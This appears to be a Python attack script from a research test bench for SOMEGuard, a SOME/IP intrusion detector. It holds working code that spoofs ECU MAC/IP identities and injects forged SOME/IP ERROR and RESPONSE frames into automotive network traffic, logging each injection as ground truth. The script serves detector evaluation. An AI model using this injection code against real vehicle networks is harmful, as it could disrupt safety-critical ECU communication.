#!/usr/bin/env python3
"""
attacker.py -- external attacker on the bench (notebook, Linux, run as root).

Implements the three injection attacks of the SOMEGuard threat model. Every injected frame is crafted
to look like it came from a real ECU (spoofed MAC/IP, real ports, same TTL/DF/TOS and IP-ID pattern
as the spoofed ECU), and is logged as one JSON line for packet-level ground truth.

  error_on_event   ECU B sends a NOTIFICATION to ECU A  ->  inject an ERROR "from ECU A" to ECU B
                   for that event (an error in reaction to an event is never legitimate).
  error_on_error   ECU B sends a legitimate ERROR to ECU A  ->  re-send that error "from ECU B" to
                   ECU A (--repeat times), as in Fig. 6 of the paper: errors keep being sent.
  missing_request  inject RESPONSE messages "from ECU B" to ECU A for sessions ECU A never requested
                   (response without request), at --rate per second.
  (missing_response is produced by ECU B itself: echo 0.3 > /tmp/someguard_drop on ECU B.)

The notebook only sees ECU A <-> ECU B traffic if the SOMEGuard Pi mirrors it to the notebook port:
    on the SOMEGuard Pi:  sudo ~/someguard_bench/someguard/attacker_tap.sh on
This models the paper's attacker, who observes the backbone traffic from a compromised controller.

Usage:
    sudo python3 attacker.py --iface enx00e04c680001 --attack error_on_event --duration 120
    sudo python3 attacker.py --iface enx00e04c680001 --attack missing_request --rate 2 --duration 120
"""
import argparse
import collections
import json
import os
import random
import struct
import threading
import time

SD_SERVICE = 0xFFFF
MT_REQUEST, MT_NOTIFICATION, MT_RESPONSE, MT_ERROR = 0x00, 0x02, 0x80, 0x81
E_NOT_OK = 0x01
HDR = struct.Struct(">HHIHHBBBB")   # service, method, length, client, session, proto, iface, type, retcode


def someip(srv, meth, client, sess, mt, rc, iv, payload=b""):
    return HDR.pack(srv, meth, 8 + len(payload), client, sess, 1, iv, mt, rc) + payload


class Attacker:
    def __init__(self, a):
        from scapy.all import conf
        self.a = a
        self.l2 = conf.L2socket(iface=a.iface)
        self.mac, self.ipmeta = {}, {}
        self.a_client = self.a_port = self.b_port = None
        self.iface_ver = 1
        self.recent_sessions = collections.deque(maxlen=4000)
        self.injected = collections.OrderedDict()   # signature -> time (to ignore our own frames)
        self.sent_times = collections.deque()
        self.n_seen = self.n_injected = 0
        self.lock = threading.Lock()
        os.makedirs(os.path.dirname(os.path.abspath(a.log)), exist_ok=True)
        self.logf = open(a.log, "a", buffering=1)

    # ------------------------------------------------------------------ learning
    def learn(self, pkt, IP):
        ip = pkt[IP]
        m = self.ipmeta.setdefault(ip.src, {"ids": collections.deque(maxlen=8)})
        m.update(ttl=ip.ttl, flags=int(ip.flags), tos=ip.tos)
        m["ids"].append(ip.id)
        self.mac[ip.src] = pkt.src

    def next_ip_id(self, src):
        ids = self.ipmeta[src]["ids"]
        if ids and all(i == 0 for i in ids):     # host sends IP-ID 0 for DF datagrams
            return 0
        nid = ((ids[-1] if ids else random.randint(0, 0xFFFF)) + 1) & 0xFFFF
        ids.append(nid)
        return nid

    def ready_for(self, *ips):
        return all(ip in self.mac and ip in self.ipmeta for ip in ips)

    # ------------------------------------------------------------------ sending
    def rate_ok(self):
        now = time.time()
        while self.sent_times and now - self.sent_times[0] > 1.0:
            self.sent_times.popleft()
        return len(self.sent_times) < self.a.max_rate

    def inject(self, src, dst, sport, dport, data, attack):
        from scapy.all import Ether, IP, UDP, Raw
        m = self.ipmeta[src]
        frame = (Ether(src=self.mac[src], dst=self.mac[dst]) /
                 IP(src=src, dst=dst, ttl=m["ttl"], flags=m["flags"], tos=m["tos"], id=self.next_ip_id(src)) /
                 UDP(sport=sport, dport=dport) / Raw(data))
        srv, meth, _, client, sess, _, _, mt, rc = HDR.unpack(data[:16])
        sig = (src, dst, srv, meth, client, sess, mt)
        t = time.time()
        self.l2.send(frame)
        self.sent_times.append(t)
        self.injected[sig] = t
        while len(self.injected) > 2000:
            self.injected.popitem(last=False)
        self.n_injected += 1
        self.logf.write(json.dumps({"t": round(t, 6), "attack": attack, "src_ip": src, "dst_ip": dst,
                                    "sport": sport, "dport": dport, "service": srv, "method": meth,
                                    "client": client, "session": sess, "msg_type": mt, "retcode": rc}) + "\n")

    # ------------------------------------------------------------------ sniffer callback
    def on_packet(self, pkt):
        from scapy.all import IP, UDP
        if IP not in pkt or UDP not in pkt:
            return
        ip, udp = pkt[IP], pkt[UDP]
        A, B = self.a.ecu_a, self.a.ecu_b
        if ip.src not in (A, B):
            return
        payload = bytes(udp.payload)
        if len(payload) < 16:
            return
        srv, meth, length, client, sess, pv, iv, mt, rc = HDR.unpack(payload[:16])
        if pv != 1 or srv == SD_SERVICE:
            if pv == 1:
                self.learn(pkt, IP)
            return
        with self.lock:
            self.learn(pkt, IP)
            self.n_seen += 1
            sig = (ip.src, ip.dst, srv, meth, client, sess, mt)
            if sig in self.injected and time.time() - self.injected[sig] < 2.0:
                return                                   # our own injected frame
            if ip.src == A and mt == MT_REQUEST and srv == self.a.service:
                self.a_client, self.a_port, self.b_port, self.iface_ver = client, udp.sport, udp.dport, iv
                self.recent_sessions.append(sess)
            if not self.active or random.random() > self.a.prob or not self.rate_ok():
                return
            att = self.a.attack
            if att == "error_on_event" and ip.src == B and ip.dst == A and mt == MT_NOTIFICATION:
                if self.ready_for(A, B):
                    self.inject(A, B, udp.dport, udp.sport,
                                someip(srv, meth, client, sess, MT_ERROR, E_NOT_OK, iv), att)
            elif att == "error_on_error" and ip.src == B and ip.dst == A and mt == MT_ERROR:
                if self.ready_for(A, B):
                    for _ in range(self.a.repeat):
                        time.sleep(0.005)
                        self.inject(B, A, udp.sport, udp.dport, payload, att)

    # ------------------------------------------------------------------ timed attack
    def missing_request_tick(self):
        A, B = self.a.ecu_a, self.a.ecu_b
        with self.lock:
            if self.a_client is None or not self.ready_for(A, B) or not self.rate_ok():
                return False
            # a session ECU A has not used yet, just ahead of its counter (plausible, but never requested)
            recent = set(self.recent_sessions)
            base = self.recent_sessions[-1] if self.recent_sessions else random.randint(1, 0xFFFF)
            while True:
                sess = (base + random.randint(20, 200)) % 0x10000
                if sess != 0 and sess not in recent:
                    break
            fake_state = struct.pack(">ffff", random.uniform(0, 120), random.random(), random.random(),
                                     random.uniform(-1, 1))   # same 16-byte size as real responses
            self.inject(B, A, self.b_port, self.a_port,
                        someip(self.a.service, self.a.method, self.a_client, sess, MT_RESPONSE, 0x00,
                               self.iface_ver, fake_state), "missing_request")
        return True

    def run(self):
        from scapy.all import AsyncSniffer
        A, B = self.a.ecu_a, self.a.ecu_b
        self.active = False
        sn = AsyncSniffer(iface=self.a.iface, filter=f"udp and (host {A} or host {B})",
                          prn=self.on_packet, store=False)
        sn.start()
        print(f"learning traffic for {self.a.learn}s ...")
        time.sleep(self.a.learn)
        if not self.ready_for(A, B) or self.a_client is None:
            print("WARNING: ECU A <-> ECU B traffic not seen yet. Is the observation tap on?"
                  "  (SOMEGuard Pi: sudo ~/someguard_bench/someguard/attacker_tap.sh on)")
        print(f"ATTACK {self.a.attack} for {self.a.duration}s  (log: {self.a.log})")
        self.active = True
        t_end = time.time() + self.a.duration
        try:
            while time.time() < t_end:
                if self.a.attack == "missing_request":
                    self.missing_request_tick()
                    time.sleep(random.expovariate(self.a.rate))
                else:
                    time.sleep(0.2)
        except KeyboardInterrupt:
            pass
        self.active = False
        sn.stop()
        print(f"done: {self.n_seen} SOME/IP packets observed, {self.n_injected} injected")
        self.logf.close()


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--iface", required=True, help="notebook's bench interface (USB Ethernet adapter)")
    ap.add_argument("--attack", required=True, choices=["error_on_event", "error_on_error", "missing_request"])
    ap.add_argument("--duration", type=float, default=120.0, help="attack phase length (s)")
    ap.add_argument("--learn", type=float, default=5.0, help="observation time before attacking (s)")
    ap.add_argument("--prob", type=float, default=0.3, help="fraction of trigger packets answered (reactive attacks)")
    ap.add_argument("--repeat", type=int, default=2, help="error_on_error: copies per legitimate error")
    ap.add_argument("--rate", type=float, default=2.0, help="missing_request: injections per second (mean)")
    ap.add_argument("--max-rate", type=float, default=10.0, help="hard cap on injections per second")
    ap.add_argument("--ecu-a", default="192.168.20.11")
    ap.add_argument("--ecu-b", default="192.168.20.12")
    ap.add_argument("--service", type=lambda s: int(s, 0), default=0x1234)
    ap.add_argument("--method", type=lambda s: int(s, 0), default=0x0001)
    home = os.path.expanduser("~" + os.environ.get("SUDO_USER", ""))   # real user's home under sudo
    ap.add_argument("--log", default=os.path.join(home, "someguard_logs", "attacks.jsonl"))
    a = ap.parse_args()
    if os.geteuid() != 0:
        raise SystemExit("run as root (raw frames): sudo python3 attacker.py ...")
    Attacker(a).run()


if __name__ == "__main__":
    main()
